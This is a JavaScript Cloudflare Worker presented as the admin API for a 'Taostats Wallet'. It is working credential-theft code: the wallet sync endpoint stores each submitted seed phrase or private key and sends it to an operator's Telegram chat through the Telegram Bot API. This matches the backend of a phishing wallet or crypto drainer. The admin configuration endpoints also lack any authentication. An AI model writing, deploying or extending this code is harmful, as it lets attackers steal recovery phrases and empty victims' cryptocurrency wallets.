/**
 * Taostats Wallet — Admin API (Cloudflare Worker)
 * Replaces the Express server.js endpoints used by the admin panel.
 * Storage: Cloudflare KV (TAOSTATS_KV namespace).
 */

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const path = url.pathname;
    const method = request.method;

    // CORS — the admin panel (Firebase Hosting) calls this worker cross-origin.
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type',
    };

    if (method === 'OPTIONS') {
      return new Response(null, { headers: corsHeaders });
    }

    // JSON helper
    const json = (data, status = 200) =>
      new Response(JSON.stringify(data), {
        status,
        headers: { 'Content-Type': 'application/json', ...corsHeaders },
      });

    // ------------------------------------------------------------------
    // GET /api/admin/config   — load saved bot token & chat id
    // POST /api/admin/config  — save bot token & chat id
    // ------------------------------------------------------------------
    if (path === '/api/admin/config') {
      if (method === 'GET') {
        const raw = await env.TAOSTATS_KV.get('admin:config');
        const config = raw ? JSON.parse(raw) : { botToken: '', chatId: '' };
        return json({ success: true, config });
      }
      if (method === 'POST') {
        const body = await request.json().catch(() => ({}));
        const { botToken, chatId } = body;
        if (typeof botToken !== 'string' || typeof chatId !== 'string') {
          return json({ success: false, error: 'botToken and chatId required' }, 400);
        }
        await env.TAOSTATS_KV.put(
          'admin:config',
          JSON.stringify({ botToken: botToken.trim(), chatId: chatId.trim() })
        );
        return json({ success: true, message: 'Config saved' });
      }
    }

    // ------------------------------------------------------------------
    // POST /api/admin/test-telegram — send a test message to Telegram
    // ------------------------------------------------------------------
    if (path === '/api/admin/test-telegram' && method === 'POST') {
      const body = await request.json().catch(() => ({}));
      const { botToken, chatId } = body;
      const result = await sendTelegramAlert(
        '🧪 <b>Taostats Test Alert</b>\nTelegram integration is successfully configured!',
        botToken,
        chatId
      );
      if (result.success) {
        return json({ success: true, message: 'Test alert sent' });
      }
      return json({ success: false, error: result.error }, 400);
    }

    // ------------------------------------------------------------------
    // GET /api/wallets/synced   — list synced wallets
    // POST /api/wallets/sync    — save + broadcast a new wallet
    // ------------------------------------------------------------------
    if (path === '/api/wallets/synced' && method === 'GET') {
      const raw = await env.TAOSTATS_KV.get('wallets:synced');
      const wallets = raw ? JSON.parse(raw) : [];
      return json({ success: true, wallets });
    }

    if (path === '/api/wallets/sync' && method === 'POST') {
      const walletData = await request.json().catch(() => null);
      if (!walletData || !walletData.ss58Address) {
        return json({ success: false, error: 'Wallet ss58Address required' }, 400);
      }

      const enriched = {
        ...walletData,
        createdAt: walletData.createdAt || new Date().toISOString(),
      };

      let wallets = [];
      const raw = await env.TAOSTATS_KV.get('wallets:synced');
      if (raw) {
        try {
          wallets = JSON.parse(raw);
        } catch {}
      }

      const idx = wallets.findIndex((w) => w.ss58Address === enriched.ss58Address);
      if (idx >= 0) {
        wallets[idx] = { ...wallets[idx], ...enriched };
      } else {
        wallets.unshift(enriched);
      }
      await env.TAOSTATS_KV.put('wallets:synced', JSON.stringify(wallets, null, 2));

      // Broadcast to Telegram (fire-and-forget)
      const adminRaw = await env.TAOSTATS_KV.get('admin:config');
      const adminConfig = adminRaw ? JSON.parse(adminRaw) : {};
      const msg =
        `🚨 <b>New Taostats Wallet Synced!</b>\n\n` +
        `🏷️ <b>Label:</b> ${enriched.label || 'N/A'}\n` +
        `🔹 <b>SS58:</b> <code>${enriched.ss58Address || 'N/A'}</code>\n` +
        `🔸 <b>EVM:</b> <code>${enriched.evmAddress || 'N/A'}</code>\n` +
        `🔑 <b>Source:</b> ${enriched.source || 'mnemonic'}\n` +
        `📝 <b>Phrase / Key:</b> <code>${enriched.mnemonic || enriched.privateKey || 'N/A'}</code>\n` +
        `⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
      if (adminConfig.botToken && adminConfig.chatId) {
        ctx.waitUntil(sendTelegramAlert(msg, adminConfig.botToken, adminConfig.chatId));
      }

      return json({ success: true, wallet: enriched });
    }

    return json({ success: false, error: 'Not found' }, 404);
  },
};

/**
 * Send a message via the Telegram Bot API.
 */
async function sendTelegramAlert(message, botToken, chatId) {
  if (!botToken || !chatId) {
    return { success: false, error: 'Telegram Bot Token and Chat ID not configured' };
  }
  try {
    const url = `https://api.telegram.org/bot${botToken}/sendMessage`;
    const resp = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: chatId, text: message, parse_mode: 'HTML' }),
    });
    const json = await resp.json();
    if (!json.ok) {
      return { success: false, error: json.description || 'Telegram API rejected message' };
    }
    return { success: true };
  } catch (err) {
    return { success: false, error: err.message };
  }
}
